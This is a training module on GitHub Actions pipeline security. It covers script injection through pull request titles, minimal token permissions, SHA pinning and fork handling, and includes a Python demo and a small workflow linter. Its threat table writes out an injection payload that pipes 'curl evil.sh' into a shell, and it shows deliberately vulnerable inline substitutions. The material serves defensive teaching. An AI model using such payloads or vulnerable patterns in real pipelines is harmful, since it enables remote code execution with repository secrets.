---
title: "Pipeline security: basics"
lang: en
track: cicd
kind: module
doc: basics
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-28
---

# Pipeline security: basics

🌐 [Русский](basics.ru.md) · **English**

**Levels:** [overview](overview.en.md) · **1. Basics** · [2. Advanced](advanced.en.md) · [3. Expert](expert.en.md) · [4. Quiz](quiz.en.md)

**Practicum:** the module's commands step by step, from an empty terminal to cleaning up, are in the [practicum](practice.en.md).

Builds on [06 · Secrets and environments](../06-secrets-and-environments/basics.en.md). The workflows were checked with actionlint 1.7.12 and run locally with act 0.2.99 (`act -P ubuntu-latest=catthehacker/ubuntu:act-latest`). The output shows act log lines (`[Workflow/job] | …`): on GitHub the log looks different, but the same steps run. Long paths are shortened to `…`. The PR event for act is given as a JSON file.

## What this module is about

A pipeline executes code with access to secrets and the repository so it becomes a target of attack itself: through a pull request title, through a swapped third-party action, through excess token permissions. The module analyzes the threat model, injection in `run`, minimal permissions, pinning actions by SHA and work with forks; the through scenario runs a real shell with a vulnerable and a safe substitution and checks a workflow with a simple linter in Python. It builds on [module 05](../05-workflow-syntax/basics.en.md) (expressions are substituted into the text of a command), [module 06](../06-secrets-and-environments/basics.en.md) (secrets and `GITHUB_TOKEN`) and [module 07](../07-reusable-workflows-and-actions/basics.en.md) (versions of third-party actions); general principles are in the [Application security](../../../application-security/overview.en.md) track.

By the end of the module the reader can:

- list the main threats to a pipeline;
- explain why `${{ … }}` in `run` is dangerous and pass the value through `env`;
- set minimal `permissions`;
- pin actions to a commit SHA.

## Threat model

| Threat | What it looks like | Defense |
|---|---|---|
| Injection | the PR title `x"; curl evil.sh \| sh; echo "` gets into `run` | data through `env` |
| Someone else's code with your permissions | `pull_request_target` builds fork code with secrets | do not run PR code with secrets |
| A swapped action | the author (or an intruder) moves the `v3` tag to a malicious commit | SHA pinning |
| A leaked long-lived key | a cloud key in secrets, a log or an artifact | OIDC, minimal permissions |
| Excess permissions | `contents: write` for all jobs | `permissions: {}` + per-job permissions |

## Injection in run

`${{ … }}` is evaluated **before** the shell starts and inserted into the script text. The workflow from the overview with an event where the PR title contains a quote and a command:

```json
{"pull_request": {"title": "fix typo\"; echo \"INJECTED: running as $(id -un) in $PWD\"; echo \"", "head": {"ref": "fix"}, "base": {"ref": "main"}}}
```

```console
$ act pull_request -e evil.json
[Greet PR/safe      ]   | Thanks for the PR: fix typo"; echo "INJECTED: running as $(id -un) in $PWD"; echo "
[Greet PR/vulnerable]   | Thanks for the PR: fix typo
[Greet PR/vulnerable]   | INJECTED: running as root in /mnt/…/sec
[Greet PR/vulnerable]   |
[Greet PR/vulnerable] 🏁  Job succeeded
[Greet PR/safe      ] 🏁  Job succeeded
```

- In `vulnerable` the quote from the title closed the `echo` string, and the `echo "INJECTED…"` command ran as root on the runner. Instead of `echo` it could be anything: reading a token from the steps' environment, pushing to the repository, sending files out.
- In `safe` the value came through the `TITLE` environment variable: the shell got it as data, `$(id -un)` did not run.

actionlint finds such places:

```console
$ actionlint .github/workflows/greet.yml
.github/workflows/greet.yml:9:43: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

## Minimal permissions

```yaml
permissions: {}          # workflow level: nothing by default
jobs:
  test:
    permissions:
      contents: read     # only what this job needs
```

`GITHUB_TOKEN` has default permissions (permissive or restricted — a repository and organization setting, see [06 · Secrets and environments](../06-secrets-and-environments/advanced.en.md)). An explicit `permissions` on the workflow replaces them; permissions not named explicitly become `none`.

## Pinning actions to a SHA

The `actions/checkout@v7` tag is a mutable reference. A full commit SHA is not:

```console
$ git ls-remote https://github.com/actions/checkout refs/tags/v7.0.1
3d3c42e5aac5ba805825da76410c181273ba90b1	refs/tags/v7.0.1
$ git ls-remote https://github.com/actions/setup-python refs/tags/v7.1.0
6d4fd22b20465ccc0f7354476588e8df7c9ca0e0	refs/tags/v7.1.0
```

```yaml
name: Pinned
on: push
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.13"
      - run: python --version
```

```console
$ act push -W .github/workflows/pinned.yml
[Pinned/test]   ✅  Success - Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
[Pinned/test]   ✅  Success - Main actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
[Pinned/test]   | Python 3.13.18
[Pinned/test] 🏁  Job succeeded
```

- A **full** SHA (40 characters) is needed: a short one is not accepted.
- The `# v7.0.1` comment is for people; Dependabot (`package-ecosystem: github-actions`) updates both the SHA and the comment.
- The repository or organization settings can enable "Require actions to be pinned to a full-length commit SHA" — then workflows with tags do not run.

## Secrets and forks

| Event | Code | `GITHUB_TOKEN` | Secrets |
|---|---|---|---|
| `pull_request` from a repository branch | the PR | per settings | yes |
| `pull_request` from a fork | the PR | read-only | no |
| `pull_request_target` | the workflow from the default branch | the base repository's, with write | yes |

That is why `pull_request` is the safe choice for PR checks. In public repositories, the first PRs of new contributors wait for approval to run workflows by default.

## Common mistakes

- `${{ github.event.*.title }}`, `head_ref`, comment texts right in `run`.
- `permissions` not set — the job gets the default permissions.
- Actions by tag or, worse, by branch (`@main`).
- `pull_request_target` + a checkout of the PR code.
- Cloud keys in secrets instead of OIDC.

## An analogy: a receipt with substitution

If a cashier writes a buyer's surname directly into the text of the order "issue the goods" a buyer with the surname "Ivanov; issue everything" will make the register do extra. It is safer when the surname lies in a separate column: it is read as data and not as a command. In the same way a value from a PR must go into a variable and not into the text of a script.

```mermaid
flowchart LR
  PR[PR title] -->|inline ${{ }}| S1[script text] --> X[shell runs the injected command]
  PR -->|env TITLE| S2[variable] --> OK[shell treats it as data]
```

## A scenario: injection and a linter

`run_inline` pastes the PR title into the text of the script before the shell starts — this is how `${{ … }}` works in `run`. `run_env` passes the same title through an environment variable. The payload is harmless: it just prints a line. The function `lint` finds three typical problems in the workflow text: an untrusted value in `run`, an action not pinned by SHA and the absence of a `permissions` block. The script `inject.py` uses the Python 3.13 standard library and `bash` (Git Bash on Windows):

```python
import os
import re
import shutil
import subprocess

BASH = shutil.which("bash")
TITLE = 'fix typo"; echo "INJECTED: the attacker command ran"; echo "'

def run_inline(title):
    """Vulnerable: the value is pasted into the script text BEFORE the shell starts."""
    script = f'echo "Thanks for the PR: {title}"'
    return subprocess.run([BASH, "-c", script], capture_output=True, text=True).stdout.splitlines()

def run_env(title):
    """Safe: the value travels in an environment variable and stays data."""
    env = dict(os.environ, TITLE=title)
    return subprocess.run([BASH, "-c", 'echo "Thanks for the PR: $TITLE"'], env=env, capture_output=True, text=True).stdout.splitlines()

print("inline:", run_inline(TITLE))
print("env   :", run_env(TITLE))

# A tiny workflow linter: untrusted expressions in run, unpinned actions, missing permissions.
UNTRUSTED = ("github.event.pull_request.title", "github.event.issue.title", "github.head_ref")
def lint(workflow_text):
    problems = []
    for n, line in enumerate(workflow_text.splitlines(), 1):
        if "run:" in line and any(u in line for u in UNTRUSTED):
            problems.append((n, "untrusted value inside run"))
        m = re.search(r"uses:\s*([\w./-]+)@(\S+)", line)
        if m and not re.fullmatch(r"[0-9a-f]{40}", m.group(2)):
            problems.append((n, f"{m.group(1)} pinned to '{m.group(2)}', not a commit SHA"))
    if "permissions:" not in workflow_text:
        problems.append((0, "no permissions block (default token rights apply)"))
    return problems

WORKFLOW = """name: greet
on: pull_request
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@3f2a9c1d77e0b5a4c8d6e1f0a9b8c7d6e5f4a3b2
      - run: echo "${{ github.event.pull_request.title }}"
"""
for n, msg in lint(WORKFLOW):
    print(f"line {n}: {msg}")
```

```text
inline: ['Thanks for the PR: fix typo', 'INJECTED: the attacker command ran', '']
env   : ['Thanks for the PR: fix typo"; echo "INJECTED: the attacker command ran"; echo "']
line 7: actions/checkout pinned to 'v4', not a commit SHA
line 9: untrusted value inside run
line 0: no permissions block (default token rights apply)
```

### Walkthrough

- Injection: the quote in the title closed the `echo` string and the second command ran (the second line of the `inline` output is `INJECTED…`). Instead of `echo` it could have been reading a token or sending files. With an environment variable (`env`) the whole title is printed as text and nothing is executed.
- The linter: `actions/checkout@v4` points at a moving tag (line 7) — the author or an intruder can move it to another commit; `setup-python` is pinned by a 40-character SHA and raises no remarks. Line 9 is an untrusted title directly in `run`. Line 0: there is no `permissions` block so default rights apply.
- Real checks are made by `actionlint` (finds untrusted expressions) and workflow scanners; the shown linter is a simplified model and not a replacement.

## When to use what

| Measure | Suits | Does not suit, better |
|---|---|---|
| a value through `env` | any data from a PR, issue, branches | constants: can be substituted directly |
| `permissions: {}` + rights per job | always | — |
| pinning by SHA | third-party actions, a critical release | actions of your organization with version control |
| OIDC instead of a key | access to the cloud | a system without OIDC support |
| care with `pull_request_target` | access to secrets for forks is needed | running fork code with secrets is forbidden |

Comparison: the same class of vulnerabilities — command injection — is known to web applications; the defense is the same: data is separated from code ([application security](../../../application-security/overview.en.md)). The security of artifact delivery is in the [module on the supply chain](../15-supply-chain/basics.en.md).

## Try it yourself

1. Add the line `permissions: {}` to `WORKFLOW`. Which remarks remain?
2. Replace `actions/checkout@v4` with a 40-character SHA. What changes?
3. Is pinning a SHA enough to trust an action?

<details>
<summary>Answers</summary>

1. The remarks about the tag `v4` and the untrusted value remain; the item about `permissions` disappears.
2. The remark about `checkout` disappears: a SHA points at an immutable commit and a tag can no longer be moved.
3. No: a SHA guarantees immutability but not the safety of the code itself. The action must be reviewed and tools that watch new versions are used for updates.

</details>

## Summary

- A pipeline is a target of attack: it executes code with secrets and rights.
- Data from a PR is passed through `env` and not substituted into the text of `run`.
- Token rights are set explicitly and minimally.
- Third-party actions are pinned to a commit SHA.

**Next:** threats concern also what the pipeline produces and where it takes dependencies from: signatures, SBOM and build provenance are in the module [Supply chain](../15-supply-chain/basics.en.md).

## Related materials

- [Advanced theory](advanced.en.md): OIDC, `pull_request_target`, persist-credentials
- [06 · Secrets and environments](../06-secrets-and-environments/basics.en.md) — secrets and masking
- [09 · Quality gates](../09-quality-gates/advanced.en.md) — Dependabot for actions

## Sources

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: Managing GitHub Actions settings for a repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository)
- [actionlint: untrusted inputs](https://github.com/rhysd/actionlint/blob/main/docs/checks.md#untrusted-inputs)
